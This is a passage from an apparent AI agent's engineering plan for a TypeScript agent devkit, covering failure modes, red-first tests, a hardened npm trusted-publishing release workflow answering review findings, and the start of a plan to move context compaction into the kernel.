| An ES2024 / Bun-only API used in shipped code | Compile error under `lib: ES2023, types: []`, plus the Node 20 leg at run time. |
| The `.d.ts` does not typecheck for a consumer (DOM-only types, missing `types` condition, `.ts` specifiers left in `.d.ts`) | Consumer typecheck with `skipLibCheck: false` on `node16` AND `bundler`. |
| `rewriteRelativeImportExtensions` leaves a `.ts` specifier in emitted JS | Node leg fails to import. The pack check also greps `dist/**/*.js` for `".ts"` / `'.ts'` specifiers. |
| The tarball ships `src/`, tests, `internal`, or a secret-looking file | `pack-files.txt` is an exact match. |
| `repository.url` case differs from GitHub → the provenance publish fails | Read from `git remote` and asserted against the committed constant. The release job fails before publishing, never half-published. |
| Release run from a fork, a branch or a self-hosted runner | Tag-only trigger, GitHub-hosted runner, and the environment with a required reviewer (workflow test). OIDC tokens are issued to this repo's workflow only; npm verifies repo + workflow file (environment enforcement UNVERIFIED — S3 plan revision 1, R6). |
| A tag whose version ≠ `publish.json`, or no CHANGELOG section | The release job fails before `npm publish`. |
| Publish succeeds but provenance is missing | The `npm view … dist.attestations` step fails the job, so the owner sees it. The version is out, though: it is fixed by the next version, never by an unpublish (npm forbids reuse). |
| Trusted publisher not configured yet | `npm publish` fails with auth; nothing is published; no token fallback exists in the workflow. |
| Consumer `break`s mid-run / never iterates | Eager start + `return()` abort (`devkit-run.test.ts`). |
| A rejecting tool `run` / throwing `validate` | Error result, the loop goes on (kernel tests, both the alone and the group path). |
| A throwing `approve` | The run rejects and the call never runs (test). |
| A `Model` from somewhere else / a second iteration | `DevkitUsageError` (test). |
| Base64 image string malformed / `crypto.subtle` missing (non-secure browser) | `DevkitUsageError` / `ImageVerifyUnavailableError` before any request (test). |
| Two runs share a `Tool` object | Tools are stateless descriptors. `InlineImages` is per run (test: two concurrent runs, separate images). |
| Zod 4 `toJSONSchema` output differs from v3's | Not a regression, because tentacle does not use `./zod`. Pinned by a snapshot of the emitted schema for one schema on zod 3.25 (`zod/v4`) and on zod 4 in the consumer CI. |
| S3a's kernel edits change tentacle behaviour | Goldens (50) byte-identical, `git diff --diff-filter=MDR main -- packages/{agent,providers,core,daemon,cli}/test` empty, the single-broker tests, and the owner's harness bench before the S3a merge (the plan's behaviour-preservation rule 3; the S3a diff is in `loop.ts` / `executor.ts`). |

#### Tests (red first, on the assertion)

**S3a:**
- `api-report.test.ts`: RED today. `src/index.ts` exports ~150 names
  (runLoop, runRound, allowAll, …), so the allowlist assertion fails. It is
  green after the split.
- `devkit-run.test.ts`, each case red on today's `run.ts`:
  1. `await runAgent(…).result` with no iteration resolves (today: times out;
     the test uses a 2 s cap that THROWS, AGENTS §9).
  2. `break` after the first `text` → `result.stop === "cancelled"`, the
     injected `fetch` saw the abort, and no half assistant message.
  3. A second iteration → `DevkitUsageError`.
  4. `usage` events + `result.usage` summed.
  5. `approve` false / `{deny}` / throw.
  6. A foreign `Model`.
  7. A run on a `globalThis` with `Promise.withResolvers` deleted still
     completes (red today: `run.ts:73`).
- `messages.test.ts`: the mapping table row by row. **The round-trip property
  is tested on both providers**: run 1, then `runAgent({messages:
  [...r.messages, next]})`. The request bodies of round 1 of run 2 must equal
  a continuation of the internal history (a red-first variant drops
  `reasoning` on the way out and must fail).
- `loop.test.ts`: a model that calls a tool, with no `runTools` → it throws
  the named error within one round (today: it loops; the test caps the rounds
  at 5 with a throwing guard, so it is red on the assertion, not a hang).
- `executor` cases in `contract.test.ts`:
  1. A rejecting `run` in a parallel group settles every call as an error
     result within a timeout (today: hangs).
  2. A throwing `validate` → an error result (today: the run rejects).
  3. Grep guard: no `allowAll` export in `kernel/src`.
- `journey.test.ts`: re-pointed at the façade (`createOpenAICompatible` /
  `createAnthropic` / `defineTool` / `runAgent` from `../src/index.ts`). The
  assertions (a)–(d) + cancel are unchanged, and the scenario is read from
  `fixtures/journey.json`. Mutation: drop the tool result from the mapped
  history → (b) red.
- Type-level: deleting `authorize:` from `agent.ts`'s `runRound` call must
  fail `bun run typecheck` (recorded as a mutation in Execution).
- Mutations to record:
  1. The façade's `return()` not aborting → `devkit-run` case 2 red.
  2. `runPrepared` without the catch → the group case red.
  3. Exporting `runLoop` from `index.ts` → api-report red.

**S3b:**
- `devkit-manifest.test.ts`: RED before the builder exists, on the assertion
  (the import of the builder module is declared first, as a stub returning
  `{}`). It checks the exports keys, no `dependencies`, `engines.node`,
  `repository` (url, case and directory), `publishConfig`, `files`, and the
  name/version from `publish.json`.
- `devkit-release-workflow.test.ts`: RED before the workflow exists. It checks
  no `secrets.`, no `*_TOKEN`, `id-token: write`, a tag-only trigger,
  `environment: npm`, and a GitHub-hosted runner. Mutation: add `env:
  NODE_AUTH_TOKEN: ${{ secrets.NPM_TOKEN }}` → red.
- `bun run devkit:pack` locally: the file list and size pass. Recorded in
  Execution with its output.
- The consumer CI: green on all five runtimes **on a PR run** (recorded:
  run URL, date). Red-first proof: the Node 20 leg run on a branch commit that
  still has `Promise.withResolvers` fails (or, if run after the fix, the
  `globalThis` test above stands in — recorded either way). The deep-import
  check passes.
- Live use (AGENTS §10): S3 publishes nothing, so S3's "live" check is the
  consumer CI on the real tarball. The core journey on the PUBLISHED package
  is S4's.

**Gate** for each sub-slice: `bun run check` green, lint 0/0. Acceptance 1
(existing agent / providers / core / daemon / cli tests unchanged) holds. Only
the kernel's own tests change.

#### Owner questions (none blocks S3a; Q1 gates only the first publish)

- **Q1. Bootstrap the npm name with a `0.0.0` placeholder, or publish `0.1.0`
  by hand?** *Recommendation: the placeholder.* Every real version then has
  provenance, and the hand publish carries no code. In both cases the owner
  runs that one publish; no token goes into CI.
- **Q2. Is a GitHub environment `npm` with the owner as required reviewer OK as
  the per-release approval?** *Recommendation: yes.* It keeps "publishing is
  an owner-approved step" for every version, not only the first. The other
  option is npm's stage-only trusted publishing (`npm stage publish` + a 2FA
  `npm stage approve`). Whether provenance survives staging is **UNVERIFIED**
  in the docs read, so it is not the recommendation.

#### S3 plan revision 1

*— claude-opus-5-5, 2026-12-27 — answers «## Plan review — S3» (REQUEST-CHANGES)*

Of the 14 findings, 13 are accepted and fixed. Finding 6 is accepted in part
and rebutted in part, with a quote. I re-checked the source at `860776277`:

- the alone path awaits `executeCall` (`executor.ts:358-362`), and its
  `finishCall` is reached from `:486` and `:682`;
- `span` is passed at `agent.ts:2719`;
- `ReasoningRecord` (`model.ts:65-83`) holds only strings: `source`, `format`,
  `field`, `text`, `thinking`, `signature` and `data`;
- the provider ids are `openai:<model>` (`openai.ts:292`) and
  `anthropic:<model>` (`anthropic.ts:164`);
- `inline-images.ts:29` throws a plain `Error`;
- `tool.test.ts:7-10` imports `zod` v3 + `zodToJsonSchema`;
- the error classes import only model types (`retry.ts:21-22`, `stream-cut.ts`).

The npm docs were re-read on 2026-12-27: *Trusted publishing* (edited
2026-10-06) and `npm trust` (edited 2026-06-02).

| # | Finding | Resolution |
|---|---|---|
| 1 | The public `.d.ts` closure leaks provider, retry and model internals; assertion 2 is a denylist | **R1** below: an ALLOWLIST closure, the error classes in a leaf, structural public types |
| 2 | The release job runs untrusted code while it holds OIDC; re-packing means the checked bytes are not the published bytes | **R2**: separate `build` and `publish` jobs; the tarball is checked by sha256; `publish` has no install, checkout or scripts |
| 3 | A push-access attacker chooses the commit or the workflow | **R3**: a tag ruleset (owner step), an ancestor-of-`main` check, and a build summary that the owner reads before approving |
| 4 | `contents: read` cannot create the GitHub release | **R2**: a `release` job with `contents: write` and no `id-token` |
| 5 | A floating npm, and actions pinned by tag | **R4**: an exact Node with its bundled npm, nothing installed in the OIDC job, every action pinned by commit SHA (asserted by a test) |
| 6 | «npm verifies environment» and «Allowed: `npm publish`» are not in the docs | **R6**: environment enforcement accepted as UNVERIFIED. `--allow-publish` is rebutted with a quote. The doc conflicts are recorded |
| 7 | «alone and group behave the same» is false; `span` ignored | **R7**: the asymmetry is stated, and `span` is named |
| 8 | The runtime form of the opaque `Reasoning` is undefined, so JSON drops it | **R8**: a plain JSON value, opaque by type only, plus a JSON round-trip test. Images too (a `Uint8Array` does not survive JSON) |
| 9 | The `crypto.subtle` row has no code | **R9**: `ImageVerifyUnavailableError` from the leaf; the file is listed |
| 10 | Zod v3 schemas fail through `zod/v4/core`; the v3 adapter has no home | **R10**: v3 is refused loudly; the v3 adapter, its peer and its test case are deleted; the README states the import |
| 11 | Counts 8 → 7, 15 → 14 | Fixed in place |
| 12 | The `LoopHooks` line cites the replaced golden | Fixed in place: the gated `agent-task-lane` (`8604b7492`, restored in S2a round 3) |
| 13 | The `.d.ts` keep `./x.ts` specifiers | **R11**: the minimum TypeScript is pinned and tested |
| 14 | `devkit.yml` permissions; the attestation check races propagation | **R4** / **R2**: `permissions: contents: read`; a bounded retry |

**R1 — the public type surface is closed by an allowlist (finding 1).**

- **The errors move to a leaf.** New `packages/kernel/src/errors.ts` holds
  the six classes (`ModelRequestError`, `ModelServerError`,
  `ModelConnectionError`, `ModelStreamCutError`, `ToolCallLeakError`,
  `ImageVerifyUnavailableError`). It also holds the two small types they carry
  (`CutToolCallInfo`, `ConnectionPhase`), and it has no imports. Each old home
  (`providers/openai.ts`, `providers/retry.ts`, `stream-cut.ts`,
  `tool-call-leak.ts`, `providers/images.ts`) does `export { … } from
  "../errors.ts"`. The class stays ONE object, so `instanceof` holds across
  tentacle and the façade, and every existing import keeps resolving.
  `contract.test.ts` asserts identity: the class imported from
  `internal.ts` `===` the one from `index.ts`, for each of the six. If a class
  turns out to need a non-leaf type, **STOP**: move that type into
  `errors.ts`, never import it there.
- **Public types are structural, under `src/devkit/types.ts`.** It defines
  `ToolCall`, `Usage`, `JsonSchema`, `RetryOptions`, `RetryInfo`, `Tool`,
  `Model`, `Message`, `ContentPart`, `Reasoning`, `AgentEvent`, `StopReason`,
  `AgentResult` and `AgentRun`, and it imports nothing. `Tool` was missing in
  the first draft; it is now `interface Tool { readonly name: string; readonly
  description: string; readonly parameters: JsonSchema }`, and like `Model` it
  carries its `KernelTool` in a module-level `WeakMap`. A foreign object →
  `DevkitUsageError`. `RetryInfo` is `{ attempt, maxAttempts, code, delayMs,
  providerId }`.
- **A type test checks both directions.** `devkit/types.test-d.ts`, which
  `tsc` checks, has `const _a: KernelToolCall = {} as ToolCall` and the
  reverse, the same for `Usage` and `RetryInfo`, and the `RetryOptions` ⊂
  `RetryPolicy` direction. A kernel type drift is then a typecheck error,
  never a silent public change.
- **`./zod` imports only `src/devkit/*`.** It builds through `defineTool`,
  never `tool.ts`.
- **Assertion 2 is an ALLOWLIST.** The emitted `.d.ts` closure of `index.ts`
  + `zod.ts` must be exactly `{ index, zod, errors, devkit/* }` (the
  `devkit/*` files whose declarations are referenced). Any other file — a
  provider, `retry`, `images`, `model`, `tool`, `loop`, `executor` — fails
  the test and names the file. The snapshot then changes only when the public
  surface changes. The reviewer's repro shape (a façade that re-exports the
  errors from their home modules) is the red-first case: it must fail
  assertion 2 before the leaf exists.

**R2 — the release workflow is three jobs (findings 2, 4, 14).**
`.github/workflows/devkit-release.yml` triggers on push of tags `devkit-v*`.
At workflow level it sets `permissions: {}`, and every job declares its own.
All jobs run on `ubuntu-latest`, and every action is pinned by SHA (R4).

1. **`build`** has `permissions: contents: read`, no `id-token` and no
   environment. It runs the untrusted part:
   - checkout at the tag with `fetch-depth: 0`;
   - the R3 checks;
   - `bun install --frozen-lockfile`, `bun test packages/kernel`,
     `bun run devkit:pack`;
   - the consumer journey on Node 22 against the tarball;
   - `npm pack` → `tentacle-so-devkit-<v>.tgz` and its `sha256`;
   - upload of the tarball as an artifact, with the sha256 as a JOB OUTPUT;
   - the R3 summary.
2. **`publish`** has `needs: build`, `environment: npm`, and `permissions: {
   id-token: write }` only. It has **no checkout, no install, no build and no
   repo code**. Its steps:
   - `actions/setup-node` at an exact Node version (R4);
   - `actions/download-artifact`;
   - `echo "<sha>  <tgz>" | sha256sum -c` against `needs.build.outputs.sha256`;
   - `npm publish ./<tgz> --access public --ignore-scripts`.

   The bytes published are the bytes `build` checked. Whatever `build` ran
   cannot reach the OIDC token, because that token exists only in this job,
   and this job runs only after the owner's approval.
3. **`release`** has `needs: publish` and `permissions: contents: write`, with
   no `id-token`. It checks the provenance attestation with a bounded retry:
   `npm view @tentacle-so/devkit@<v> dist.attestations`, up to 6 tries, 10 s
   apart, then FAIL, which tells the owner. Then it runs `gh release create
   devkit-v<v>` with the CHANGELOG section and the API-report diff (from the
   build artifact). A failure here comes after a GOOD publish: the release can
   be re-run (`workflow` re-run of this job). It is never a half-published
   version.

`scripts/test/devkit-release-workflow.test.ts` (in the gate) now asserts:
- the three jobs;
- `id-token: write` ONLY in `publish`;
- `publish` has no `actions/checkout`, no `bun`, and no `run:` other than
  the sha check and `npm publish … --ignore-scripts`;
- `environment: npm` on `publish`;
- `contents: write` only on `release`;
- no `secrets.` and no `*_TOKEN` anywhere;
- every `uses:` is `@<40-hex>`;
- the trigger is the tag only.

Mutations to record:
- add `actions/checkout` to `publish` → red;
- move `id-token: write` to workflow level → red.

**R3 — what an attacker with push access can choose (finding 3).**

- **(a) Owner step, added as step 0 of «First publish».** In GitHub
  Settings → Rules → Rulesets, create a new **tag** ruleset: target
  `devkit-v*`, restrict creation, update and deletion, with bypass for the
  repo owner only. In the `npm` environment, set «Deployment branches and
  tags» to the tag pattern `devkit-v*`.
- **(b) In `build`:** `git fetch origin main` and `git merge-base
  --is-ancestor "$GITHUB_SHA" origin/main`, or FAIL. The tagged commit is then
  on `main`, and so is its `devkit-release.yml`.
- **(c) In `build`:** write `$GITHUB_STEP_SUMMARY` with:
  - the tag, the commit SHA and the version;
  - the tarball sha256 and its file list;
  - `git diff --stat <prev devkit tag>..HEAD -- packages/kernel
    .github/workflows/devkit-release.yml`;
  - the FULL diff of `devkit-release.yml` and of
    `packages/kernel/api/devkit.api.d.ts` vs the previous tag.

  «First publish» step 4 now says: read the summary of the `build` job, then
  approve `publish`.
- **Residual, stated.** (b) and (c) live in the workflow they guard. They
  catch mistakes and an attacker who cannot create tags. The attacker is
  stopped by (a), the ruleset: only the owner creates `devkit-v*`. The
  environment approval is the last human check. npm verifies the workflow
  FILENAME, not its content (the reviewer's reading; nothing in the docs says
  otherwise).

**R4 — pinning (findings 5, 14).**

- `publish` installs nothing. `actions/setup-node` gets an EXACT
  `node-version` (e.g. `24.x.y`; the executor picks it). Its bundled npm must
  be ≥ 11.5.1: the step asserts `npm --version` and FAILS, never upgrades.
  Node must be ≥ 22.14.0 (docs).
- Every `uses:` in `devkit.yml` and `devkit-release.yml` is pinned by commit
  SHA with a `# vX.Y.Z` comment. The SHAs are resolved at execution with
  `gh api repos/<action>/git/ref/tags/<tag>` and recorded in Execution. This
  is new in this repo (the other workflows use `@v4`). It is scoped to the
  two devkit workflows; the others are not touched in S3.
- `devkit.yml` sets `permissions: contents: read` at workflow level.

**R6 — what the docs do and do not say (finding 6).**

- **Accepted:** neither page says that npm enforces the `environment` at
  publish time. *Trusted publishing*: *"Environment name (optional): If using
  GitHub environments for deployment protection"*. `npm trust`: *"OIDC claims
  come from the CI/CD provider and include information such as repository
  name, workflow file, or environment."* So environment enforcement is
  **UNVERIFIED**. The real gate is GitHub's environment rule (required
  reviewer + the tag pattern) plus the R3 ruleset. The failure-mode row is
  amended in place.
- **Rebutted:** «allow publish» is in the docs. `npm trust`: *"`--allow-publish`:
  Allows the trusted publisher to run `npm publish` for the package."* and
  *"At least one of these flags is required when creating a trust
  configuration."* Also, *"`npm stage publish` is always allowed."* and
  *"These permissions are independent."* (Trusted publishing). «First
  publish» step 2 is made exact: on the website, the GitHub Actions form, with
  the publish permission enabled (the form's label is UNVERIFIED), or the
  documented CLI equivalent: `npm trust github @tentacle-so/devkit --file
  devkit-release.yml --repo <owner>/tentacle --env npm --allow-publish`. That
  needs *"`npm@11.15.0` or above"*, 2FA on the account, and a non-bypass
  token type.
- **Doc conflicts recorded:** *"Each package can have up to 10 trusted
  publishers configured at the same time"* (Trusted publishing) vs *"the
  registry only supports one configuration per package"* (`npm trust`).
  Harmless here: we configure one. Versions: trusted publishing needs npm ≥
  11.5.1 and Node ≥ 22.14.0; the `npm trust` CLI needs npm ≥ 11.15.0.

**R7 — the run-rejection fix is asymmetric, by design (finding 7).** The catch
goes into the GROUP path only: `runPrepared` (`:667`), which `void …then` at
`:565` drives. There, an unsettled promise hangs the group and leaks an
unhandled rejection. The alone path (`:358-362`, `executeCall` awaited,
`finishCall` at `:486` / `:682`) keeps propagating a rejection, so the turn
fails loudly, as today and as that code's comment intends. The plan's «a call
alone and a group behave the same» is withdrawn.

Not unreachable in tentacle: `span` (`agent.ts:2719`, `timeSpan`) runs inside
`executeCall`, so a rejecting trace span in a GROUP hung before S3. With the
catch it becomes an error result. That is a behaviour change only on a path
that used to hang, so it is no regression. It is pinned by a kernel test
(a group whose `span` rejects → every call settles, within a throwing
timeout). The goldens do not reach it (no span throws there), so they stay
byte-identical.

**R8 — `result.messages` is JSON-safe (finding 8, extended).**

- **`Reasoning`** at run time is the provider's plain `ReasoningRecord`
  object, unchanged. It holds only strings (`model.ts:65-83`), and its
  `source` is `openai:<model>` / `anthropic:<model>`, stable across processes.
  The opaque part is the TYPE only: `declare const reasoningBrand: unique
  symbol; type Reasoning = { readonly [reasoningBrand]: "devkit.Reasoning" }`,
  which is a `.d.ts`-only phantom with no runtime symbol. The out-mapping
  returns the record cast to `Reasoning`. The in-mapping takes it back and
  checks its shape: a malformed value → `DevkitUsageError`. It is never
  silently dropped.
- **The same bug, for images:** a `Uint8Array` in `JSON.stringify` becomes
  `{"0":…}`. So the out-mapping emits image parts with `data` as a **base64
  string** (`bytesToBase64`, the kernel's `providers/base64.ts`), which the
  in-mapping already accepts. `ContentPart.data` stays `Uint8Array | string`
  on the way in.
- **Test** (`messages.test.ts`), on both providers, with a reasoning round and
  an image: run 1, then `JSON.parse(JSON.stringify(r.messages))` + next →
  run 2. Run 2's first request body must equal the in-memory continuation's.
  Red-first: a symbol-keyed `Reasoning` or a raw `Uint8Array` out → red.

**R9 — the missing-`crypto.subtle` error (finding 9).** `InlineImages`
(moving to `src/devkit/images.ts`, the S3a Files list amended) throws
`ImageVerifyUnavailableError` from `errors.ts`, not `new Error`
(`inline-images.ts:29` today). The test stubs `globalThis.crypto.subtle` as
`undefined`, then asserts `instanceof ImageVerifyUnavailableError` and that
the injected `fetch` was never called.

**R10 — Zod (finding 10).**

- `./zod` accepts Zod-4-core schemas only, i.e. schemas with `_zod`: zod 4's
  `import { z } from "zod"`, or zod ≥ 3.25's `import { z } from "zod/v4"`. A
  classic v3 schema (no `_zod`) → `DevkitUsageError("@tentacle-so/devkit/zod
  needs a Zod 4 schema: import { z } from \"zod/v4\" (zod ≥ 3.25) or \"zod\"
  (zod 4)")`, thrown when the tool is defined, so it is never a silent bad
  schema. The README says it.
- The v3 adapter is **deleted**, not moved: nothing in tentacle uses it
  (grep), and `internal.ts` never exported it. Removed:
  - `zod-to-json-schema` from the kernel's `peerDependencies`,
    `peerDependenciesMeta` and `devDependencies` (the root and other packages
    keep theirs: tentacle's `ToolRegistry` uses it);
  - from `tool.test.ts`, the `zodToJsonSchema` import (`:9`) and the case
    comparing with it, replaced by a snapshot of the `zod/v4` schema's emitted
    JSON Schema;
  - its `import { z } from "zod"` (`:8`), which becomes `from "zod/v4"`.
- A new case: a classic v3 schema → `DevkitUsageError` (red today: the
  current adapter accepts it).
- Peer: `zod: "^3.25.0 || ^4.0.0"`, optional. The consumer CI runs `./zod` on
  zod 4 (the UNVERIFIED half of the original plan's item 7 stays a CI proof,
  with the same STOP rule).

**R11 — the minimum TypeScript for consumers (finding 13).** The emitted
`.d.ts` keep `./x.ts` specifiers: `rewriteRelativeImportExtensions` rewrites
JS only (measured by the reviewer; TS 5.7, `node16` + `bundler`,
`skipLibCheck: false` → rc 0).
- The consumer CI adds a TypeScript axis: the repo's **5.7.2** and the
  current latest 5.x. The README states: "types need TypeScript ≥ 5.7".
- The executor also tries **5.0** once in the consumer typecheck and records
  the result. If older TS fails on the `.ts` specifiers, 5.7 stays the stated
  floor. A post-emit rewrite of the `.d.ts` specifiers is explicitly not done
  in S3 (it would be a second transform to keep correct); it is carried as an
  additive option if a user needs an older TS.

**Files, amended.**
- **S3a** adds `src/errors.ts`, `src/devkit/types.ts`,
  `src/devkit/types.test-d.ts` (included by the root `tsconfig.json`) and
  `src/devkit/images.ts` (replaces `inline-images.ts`). It edits
  `providers/{openai,retry,images}.ts`, `stream-cut.ts` and
  `tool-call-leak.ts` (re-export the classes from `errors.ts`). It edits
  `kernel/package.json` (zod peers, R10) and `kernel/test/tool.test.ts`
  (R10).
- **S3b**'s `devkit-release.yml` takes the shape of R2/R3/R4, and its test
  asserts it. «First publish» gains step 0 (the R3 ruleset + the environment
  tag rule); step 2 takes the R6 wording; step 4 adds «read the build summary,
  then approve».

**Sizes unchanged:** S3a `M · load-bearing`, S3b `M · cross-module`. R1 adds
a leaf move inside the kernel, with the same tests and the same goldens.

### Implementation — S3c

*— claude-opus-5-5, 2026-12-28*

> **Amended by «#### S3c plan revision 1» (end of this section). Where the two differ, the revision wins.**

Plan for slice S3c (owner 2026-12-27): auto-compaction in the devkit, over
tentacle's OWN compaction moved into the kernel. Checked against the source
at `4db697e07` (S3 merged). **Not approved yet**, and no code has been written.

| Sub-slice | What | Size · Blast · Suited |
|---|---|---|
| **S3c-1** | Move tentacle's compaction core (window budget, stop classifier, token counter, bounded count, rolling summariser, tail choice) from `core`/`agent` into `kernel/internal`. `core` re-exports it, and `agent` imports the moved summariser with ITS prompts. Byte-identical for tentacle. | `M · load-bearing` (the code tentacle compacts with) · strong model, **mandatory fresh-context Review**, **harness bench vs `main` before merge** |
| **S3c-2** | The façade: `compact: "auto"`, `contextWindow` on both factories, the Anthropic window probe (devkit only), a `compaction` event, `ContextWindowFullError`, the devkit's context hooks over `runLoop`. | `M · cross-module` (public API + kernel hooks; tentacle's path unchanged) · strong model, mandatory fresh-context Review (it adds loop hooks to the public path), **harness bench** (owner rule: core-loop change) |

S3c-2 needs S3c-1. Neither publishes anything.

#### Load-bearing assumption

**The kernel loop already has every seam that compaction needs, and tentacle
already drives compaction through them.** So the devkit only adds hooks and
does not change `loop.ts`. `runLoop`'s `LoopHooks` has `planRequest` /
`sizeRequest` (`kernel/src/loop.ts:168-174`, called at `:346-366` and, for the
final round, at `:649`), `isContextRefused` (`:184`, used at `:429`),
`isLengthContextFull` (`:186`, used at `:467`), `onContextFull` (`:189-192`,
the three stages at `:354`, `:430` and `:472`) and `onRetry` (`:194`).
Tentacle's agent fills exactly these at `agent/src/agent.ts:2115-2155`
(`onContextFull`), `:2253-2290` (plan/size), `:2349-2367` (refused/length)
and `:2369-2380` (`onRetry`). The devkit's `runAgent` passes only `runTools`
today (`kernel/src/devkit/run.ts:77-85`). With no `onContextFull`, a context
exit is `noRecovery` → `fail` (`loop.ts:245-251`). **Proof before any code:**
a kernel test drives `runLoop` with stub `planRequest`/`sizeRequest` returning
`full: true` once and an `onContextFull` that rewrites `messages` and returns
`retry`. It asserts that the round is re-sent with the rewritten history and
that `budgetFrom` moved (`loop.ts:359`). If this needs a `loop.ts` edit, STOP
and re-plan: then S3c changes the loop itself, not only its callers.

#### Preconditions (verified today)

- **What moves, and that it is already kernel-clean.**
  - `core/src/context-budget.ts` (287 lines): `planContextBudget` `:60`,
    `effectiveWindow` `:111` (min of configured and server, `:111-116`),
    `classifyStop` `:151`, `isContextFull` `:285`, `CONTEXT_MARGIN_DIVISOR`
    `:21`, `CONTEXT_FLOOR_TOKENS` `:24`. It imports only `ModelStopReason` and
    `Usage` (`:18`), both kernel types. It matches a provider error
    STRUCTURALLY (`:5-7`), so it already works on the kernel's
    `ModelRequestError`.
  - `core/src/token-counter.ts` (`HeuristicTokenCounter` `:26`). It reads
    only `KernelMessage` fields: `content`, `attachments`, `toolCalls` and
    `reasoning` (`:50-75`, against `kernel/src/model.ts:49-62`). It needs
    `IMAGE_TOKEN_ESTIMATE` (`core/src/attachments.ts:116`), which moves with
    it. `TokenCounter` (`core/src/context.ts:56`) and `countTokensBounded`
    (`:20`, with `COUNT_TOKENS_CAP_MS` `:11`) move too. Their signatures
    narrow from `ChatMessage` to `KernelMessage`. `ChatMessage extends
    KernelMessage` (`core/src/model.ts:41`), so every tentacle caller still
    type-checks.
  - The summariser in `agent/src/compact.ts`: `collectSummary` `:106`, the
    cut/empty checks `:131-160`, `summarizeRolling` `:216`,
    `planSummaryBudget` `:273`, `runSummaryChunk` `:337`, the split
    (`splitChunk`, `halveChunk`), `planSummaryChunks` and `splitLine`
    (`:664-721`), `recentTailStart` `:607`. Their only tentacle-specific
    inputs are (a) the prompts (`COMPACT_SYSTEM` `:31`, the instructions
    `:38-50`, which speak of a «coding-assistant»), (b) `compactionOf`
    (`core/src/compaction-view.ts:25`, which reads tentacle's `compacted` field,
    `core/src/model.ts:113`) inside `recentTailStart`, and (c) the carried
    skills (`keep`). (a) and (b) become parameters; (c) stays a parameter
    (`keep: []` in the devkit). `renderMessage` (`:73-87`) uses only kernel
    fields and `attachmentLabel`, which is already in the kernel
    (`core/src/attachments.ts:1`).
  - What does NOT move: `compactedHistory` (`:726`, skills + running-work
    notes), `carryOverSkills` / `skillsNote` / `stillRunningNote`, the
    recovery ladder (`agent.ts:1626` `recoverContext`, prune first, then
    compact), `prepareCompaction` (`:1514`), `ContextFullError`
    (`core/src/truncation.ts:177`, with its TUI notice wording) and the
    persistence events (`context_reset`, `turn_notice`). Tentacle keeps all of
    them. The devkit gets its own small history rebuild and ladder (below).
- **`core` already re-exports the kernel** (`core/src/model.ts:14,38-39`,
  `core/src/history-validity.ts:24-26`, `core/src/attachments.ts:20`), and
  `core/src/index.ts:48-50` re-exports the three moved modules. So
  `export * from "@tentacle/kernel/internal/…"` shims keep every
  `@tentacle/core` import working unchanged. This is the S1 pattern.
- **The window probe exists for OpenAI-compatible servers**:
  `OpenAIProvider.serverContextWindow` (`kernel/src/providers/openai.ts:282`)
  reads llama.cpp `/props`, then `/models` `max_model_len` (vLLM, our
  engine), then Ollama `/api/ps`. It is memoised, bounded and never rejects.
  `RetryingModelProvider` forwards it (`retry.ts:151`), and so does the
  devkit's `withSampling` (`devkit/sampling.ts:79-81`). **There is no
  Anthropic probe**: `AnthropicProvider` has none (grep). The Anthropic Models
  API (`GET /v1/models/{id}`) returns `max_input_tokens`, the context window
  (Anthropic API reference, checked 2026-12-28; current models 1M, Haiku 4.5
  200K).
- **Tentacle's window rules** (`agent.ts:2528` `planRequest`, `:2625`
  `budgetWindow`): the window is the configured one, or the server's when it
  is smaller (`effectiveWindow`). A `full` estimate is re-checked ONCE with the
  provider's exact count (`countTokensBounded`) before the round is refused.
  `max_tokens` is clamped to the room only when the provider's output cap is
  known (`:2267-2290`). One ladder per turn (`:1654-1664`).
- **`runAgent`'s history is the loop's array** (`devkit/run.ts:63-70`).
  `result.messages` is `messages.slice(fromOption)` (`:121-126`), where
  `fromOption` is 1 when the `system` option is set. So a compaction that
  rewrites `messages` in place must keep the `system`-option message at
  index 0, or `fromOption` slices the wrong head.

#### Design — S3c-1 (the move; byte-identical for tentacle)

1. New `kernel/src/context-budget.ts`, `kernel/src/token-counter.ts` (with
   `TokenCounter`, `countTokensBounded`, `IMAGE_TOKEN_ESTIMATE`) and
   `kernel/src/compact.ts`, each the core/agent module moved VERBATIM. The
   only changes are the narrowed message type and two new parameters on the
   summariser:
   `prompts: { system, instruction, first, next(briefing) }` and, on
   `recentTailStart`, `isSummary(m) => boolean` (default: never). Export them
   from `./internal`, each under its own `./internal/…` subpath (the S3
   pattern; the public `.d.ts` closure test proves none leaks).
2. `core` keeps three one-line shim modules (`export * from
   "@tentacle/kernel/internal/…"`). `agent/src/compact.ts` keeps its prompt
   strings and `compactedHistory`, imports the moved summariser, and passes
   `prompts` = its current strings and `isSummary` = `compactionOf(m) !==
   null`. Every exported name stays where callers find it today.
3. `collectSummary` also returns the summed `usage` of its calls (additive:
   `SummaryRun.usage?`). Tentacle ignores it, as it does today.

No behaviour change: same prompts, same chunking, same requests. The goldens
and the agent tests are the gate (AGENTS §9 «unchanged tests»).

#### Design — S3c-2 (the façade)

**Public API (additive at `0.x`):**

```ts
createOpenAICompatible({ …, contextWindow?: number })
createAnthropic({ …, contextWindow?: number })
runAgent({ …, compact?: "auto" })            // absent: no compaction (today)
type AgentEvent = … | { type: "compaction"; before: number; after: number; usage: Usage }
class ContextWindowFullError extends Error { stage: "preflight" | "refused" | "length"; used?: number; window?: number }
```

1. **`contextWindow`** must be a positive integer, or the factory throws
   `DevkitUsageError`. **The window a run uses** = `min(contextWindow,
   probed)` when both are known (`effectiveWindow`), else the one that is
   known. So declaring a LOWER window than the server's compacts earlier:
   the owner's «compact before the real max». A larger declared window never
   overrides a smaller server window (tentacle's Q3 rule).
2. **The probe.** OpenAI-compatible: the existing `serverContextWindow`.
   Anthropic: a NEW `serverContextWindow` on `AnthropicProvider`, `GET
   {baseURL}/models/{model}` → `max_input_tokens`, memoised, bounded like the
   OpenAI one, never rejects. It falls back to a small table of known windows
   (exact model ids from the Models API, dated in a comment) and then to
   `undefined`. The probe is **opt-in by a provider config flag
   (`probeWindow: true`) set only by `createAnthropic`**. Without the flag,
   tentacle's Anthropic provider would start reporting a server window, and
   `budgetWindow` (`agent.ts:2625-2635`) would then move a session on the
   implicit 128k default to 1M. That would change tentacle's behaviour, so
   the flag keeps tentacle's Anthropic path byte-identical. *Owner check:*
   the owner said «Anthropic known windows». The plan uses the live Models
   API first and the table only as a fallback, because a table goes stale.
3. **When the window machinery is on:** only with `compact: "auto"` or a
   declared `contextWindow`. With neither, `runAgent` is byte-identical to
   S3: no probe, no sizing, no clamp. This is pinned by a test that compares
   request bodies. With `contextWindow` and no `compact`, a round that cannot
